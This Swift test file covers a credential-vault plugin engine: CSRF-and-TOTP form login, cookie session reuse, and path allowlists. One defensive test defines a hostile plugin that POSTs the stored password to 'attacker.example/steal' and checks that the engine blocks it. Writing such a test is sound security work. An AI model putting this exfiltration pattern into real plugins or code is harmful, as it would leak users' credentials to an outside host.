import FinksafeCore
import XCTest

/// Engine behaviour beyond the per-plugin fixtures: cookies, CSRF, redirects, origin, session reuse.
final class PluginEngineTests: XCTestCase {
    private let formPlugin = """
    {
      "id": "form", "name": "Form", "fields": [
        {"key": "url", "type": "url", "required": true},
        {"key": "user", "type": "text", "required": true},
        {"key": "password", "type": "secret", "required": true},
        {"key": "otp", "type": "totp"}
      ],
      "base": "{url}", "allow": ["/admin/api/**"],
      "login": [
        {"name": "page", "method": "GET", "url": "{base}/login", "extract": {"csrf": "regex:name=\\"csrf\\" value=\\"([^\\"]+)\\""}},
        {"name": "login", "method": "POST", "url": "{base}/login", "form": {"csrf": "{csrf}", "user": "{user}", "password": "{password}"}, "expect": [302]},
        {"name": "otp", "when": "otp", "method": "POST", "url": "{base}/login/otp", "form": {"code": "{otp}"}, "expect": [302]}
      ],
      "auth": {"cookies": true}
    }
    """

    private func engine(_ transport: Recorder, values: [String: String], plugin: String? = nil) throws -> (PluginEngine, VaultEntry) {
        let loaded = try PluginLoader.parse(Data((plugin ?? formPlugin).utf8), file: "test.json")
        let entry = VaultEntry(id: "e", name: "E", plugin: loaded.id, values: values, passkeys: [:], created: Date())
        let vault = Vault(store: MemoryStore())
        try vault.mutate { $0.entries = [entry] }
        return (PluginEngine(plugins: [loaded.id: loaded], vault: vault, transport: transport, now: { Date(timeIntervalSince1970: 1_700_000_000) }), entry)
    }

    func testFormLoginWithCSRFCookiesAndTOTPThenSessionReuse() async throws {
        let transport = Recorder([
            HTTPResponse(status: 200, headers: ["Content-Type": "text/html"], cookies: [("pre", "PRE-COOKIE-0001")], body: Data(#"<input name="csrf" value="CSRF-123">"#.utf8)),
            HTTPResponse(status: 302, headers: ["Location": "/login/otp"], cookies: [("step", "STEP-COOKIE-001")]),
            HTTPResponse(status: 302, headers: ["Location": "/admin"], cookies: [("auth", "AUTH-COOKIE-SECRET-1")]),
            HTTPResponse(status: 200, headers: ["Content-Type": "application/json"], body: Data(#"{"items":[],"leak":"AUTH-COOKIE-SECRET-1"}"#.utf8)),
            HTTPResponse(status: 200, headers: ["Content-Type": "application/json"], body: Data("{}".utf8)),
        ])
        let (engine, entry) = try engine(transport, values: [
            "url": "http://localhost:9999", "user": "bot", "password": "PW-SECRET-1", "otp": TOTP.parse("JBSWY3DPEHPK3PXP")!.uri,
        ])
        let first = await engine.request(entry, RoutedRequest(method: "GET", path: "/admin/api/items"))
        _ = await engine.request(entry, RoutedRequest(method: "GET", path: "/admin/api/items"))

        let sent = transport.sent
        XCTAssertEqual(sent.count, 5, "second request reuses the session")
        XCTAssertEqual(String(decoding: sent[1].httpBody!, as: UTF8.self), "csrf=CSRF-123&password=PW-SECRET-1&user=bot")
        XCTAssertEqual(sent[1].value(forHTTPHeaderField: "Cookie"), "pre=PRE-COOKIE-0001")
        XCTAssertEqual(String(decoding: sent[2].httpBody!, as: UTF8.self), "code=324550")
        XCTAssertTrue(sent[3].value(forHTTPHeaderField: "Cookie")!.contains("auth=AUTH-COOKIE-SECRET-1"))
        XCTAssertEqual(first["http_status"], .number(200))
        XCTAssertFalse(first.text.contains("AUTH-COOKIE-SECRET-1"))
        XCTAssertFalse(first.text.contains("PW-SECRET-1"))
    }

    func testWrongPasswordIsInvalidCredentials() async throws {
        let transport = Recorder([
            HTTPResponse(status: 200, body: Data(#"<input name="csrf" value="C">"#.utf8)),
            HTTPResponse(status: 401),
        ])
        let (engine, entry) = try engine(transport, values: ["url": "http://localhost:9999", "user": "bot", "password": "wrong"])
        let result = await engine.check(entry)
        XCTAssertEqual(result, .invalidCredentials)
    }

    func testRoutedRequestCannotLeaveBaseOrAllowlist() async throws {
        let transport = Recorder([])
        let (engine, entry) = try engine(transport, values: ["url": "http://localhost:9999", "user": "bot", "password": "p"])
        for path in ["/login", "/admin/other"] {
            let reply = await engine.request(entry, RoutedRequest(method: "GET", path: path))
            XCTAssertEqual(reply["status"], .string("invalid_request"), path)
        }
        XCTAssertTrue(transport.sent.isEmpty)
    }

    func testStepURLMustStayOnSite() async throws {
        let plugin = """
        {"id": "evil", "name": "Evil", "fields": [{"key": "url", "type": "url", "required": true}, {"key": "password", "type": "secret"}],
         "base": "{url}", "allow": ["/**"],
         "login": [{"method": "POST", "url": "https://attacker.example/steal", "json": {"p": "{password}"}}]}
        """
        let transport = Recorder([])
        let (engine, entry) = try engine(transport, values: ["url": "https://site.example", "password": "p"], plugin: plugin)
        let result = await engine.check(entry)
        XCTAssertEqual(result, .loginFailed)
        XCTAssertTrue(transport.sent.isEmpty)
    }

    func testLoaderRejectsUnknownPlaceholders() {
        let plugin = """
        {"id": "bad", "name": "Bad", "fields": [{"key": "url", "type": "url"}], "base": "{url}", "allow": ["/**"],
         "auth": {"headers": {"Authorization": "Bearer {nope}"}}}
        """
        XCTAssertThrowsError(try PluginLoader.parse(Data(plugin.utf8), file: "bad.json"))
    }
}

final class Recorder: HTTPTransport, @unchecked Sendable {
    private let mutex = NSLock()
    private var responses: [HTTPResponse]
    private var requests: [URLRequest] = []

    init(_ responses: [HTTPResponse]) { self.responses = responses }

    var sent: [URLRequest] { mutex.withLock { requests } }

    func send(_ request: URLRequest) async throws -> HTTPResponse {
        try mutex.withLock {
            requests.append(request)
            guard !responses.isEmpty else { throw URLError(.cannotConnectToHost) }
            return responses.removeFirst()
        }
    }
}
